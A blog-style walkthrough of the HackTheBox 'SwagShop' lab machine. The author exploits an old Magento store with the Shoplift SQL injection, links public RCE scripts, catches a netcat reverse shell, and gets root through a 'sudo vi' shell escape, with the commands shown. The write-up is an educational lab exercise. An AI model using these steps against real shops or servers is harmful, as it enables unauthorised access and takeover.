---
title: "Hackthebox SwagShop Walkthrough"
description: "Hackthebox SwagShop Walkthrough"
date: 2026-11-13 16:28:18 +0530
categories: [Walkthrough]
tags: [hackthebox,SwagShop,Walkthrough,Linux]
image :
    path : /assets/img/swagshop/banner.png
---

- SwagShop is a Linux Easy Level Machine . it runs an old Magento store , so i use the Shoplift SQLi to create my own admin account , chain a known authenticated RCE for a shell , and then abuse a `sudo vi` rule to pop root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap .

```
$ nmap -sC -sV -p- 10.129.229.138 --min-rate=5000 -oN swagshop.nmap

22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Did not follow redirect to http://swagshop.htb/
```

- the web root redirects to `swagshop.htb` , so i add that to my hosts file .

```
$ cat /etc/hosts
10.129.229.138	swagshop.htb
```

![](/assets/img/swagshop/20251007142726.png)

- the site is a Magento eCommerce store . Magento has a long history of nasty bugs , so a CMS-specific vuln is the obvious path .

![](/assets/img/swagshop/20251007143013.png)
![](/assets/img/swagshop/20251007143253.png)
![](/assets/img/swagshop/20251010160553.png)
![](/assets/img/swagshop/20251007143435.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the version here is vulnerable to the Magento "Shoplift" bug `CVE-2015-1397` , an unauthenticated SQL injection against the admin install path . there's a public script that uses it to insert a brand new admin user straight into the database .

```
http://swagshop.htb/index.php/customer/account/create/
```

![](/assets/img/swagshop/20251010155007.png)
![](/assets/img/swagshop/20251010155446.png)
![](/assets/img/swagshop/20251010160558.png)
![](/assets/img/swagshop/20251010160543.png)

- running it gives me working admin credentials for the Magento backend .

![](/assets/img/swagshop/20251010160716.png)

```
https://github.com/0xDTC/Magento-eCommerce-RCE-CVE-2015-1397
```

- once i'm admin , i use a second public exploit that leverages authenticated access to drop a PHP payload and get code execution . there are a couple of forks of this , both work the same way .

![](/assets/img/swagshop/20251010162219.png)
![](/assets/img/swagshop/20251010162232.png)
![](/assets/img/swagshop/20251010162632.png)

```
https://github.com/Hackhoven/Magento-RCE
```

![](/assets/img/swagshop/20251010162929.png)
![](/assets/img/swagshop/20251010163023.png)
![](/assets/img/swagshop/20251010163130.png)
![](/assets/img/swagshop/20251010163251.png)
![](/assets/img/swagshop/20251010163258.png)

- i catch the shell as `www-data` and the user flag is in haris's home .

```
$ rlwrap nc -nvlp 1234
connect to [10.10.15.43] from (UNKNOWN) [10.129.229.138]
www-data@swagshop:/var/www/html$ python3 -c 'import pty; pty.spawn("/bin/bash")'
www-data@swagshop:/home/haris$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- `sudo -l` as www-data shows the whole box .

```
www-data@swagshop:/home/haris$ sudo -l

User www-data may run the following commands on swagshop:
    (root) NOPASSWD: /usr/bin/vi /var/www/html/*
```

- www-data can run `vi` as root on anything under the web root . `vi` has a shell-escape , so i open any matching file as root and drop to a shell from inside the editor .

```
sudo /usr/bin/vi /var/www/html/index.php
:set shell=/bin/sh
:shell
# whoami
root
# cat /root/root.txt
```

- SwagShop done . an old Magento install is a goldmine , the Shoplift SQLi made me admin , an authenticated RCE gave the shell , and the lazy `sudo vi` rule on the web root was the root . always check what `sudo` lets a service account run , editors with shell escapes are a classic .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
